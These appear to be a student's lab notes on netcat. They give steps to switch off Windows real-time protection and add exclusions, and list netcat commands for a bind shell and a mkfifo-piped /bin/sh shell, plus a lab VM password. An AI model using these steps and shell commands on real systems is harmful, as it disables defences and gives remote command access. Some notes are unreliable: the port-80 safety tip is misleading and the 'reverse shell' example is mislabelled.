1. go to virus and threat prot
2. switch off real time prot
3. go to "exclusion" section 
4. add any folder to be excluded from it's protection
5. download netcat for windows
6. when in the netcat folder in files, type cmd to use netcat on windows

in windows terminal:

nc.exe [ip address] [port number] : command to enter connection 

nc.exe [ip address] [port number] > [file] : receiving file while entering a connection 

nc.exe -l -p [portnumber) -e cmd.exe : making server while having the client open a command line when making the connection 

password for windows vm: Passw0rd!

Shell: the current terminal tab being used 

Bind shell: the listener is the victim 
1. nc.exe -l -p [port number] -e cmd.exe
when used on the client, the client can see the documents from the server's machine

protection from attack:
- check connections from other devices (if it's port 80, you're fine)

Reverse Shell: the listener is the attacker machine
- (in linux)
- rm -f /tmp/fifo; mkfifo /tmp/fifo; cat /tmp/fifo | /bin/sh -i 2>&1 | nc -l [port number]> /tmp/fifo
_______________________________________________________________^ redirect std. error to std. out  
- when the client inputs the the netcat to make the connection, they are switched to the linux format, making it possible to see stuff

1. what i receive from nc connection store it inside fifo file (pwd)
2. send fifo file contents to the shell
3. output of executing command on shell will be sent through me to the receiver machine  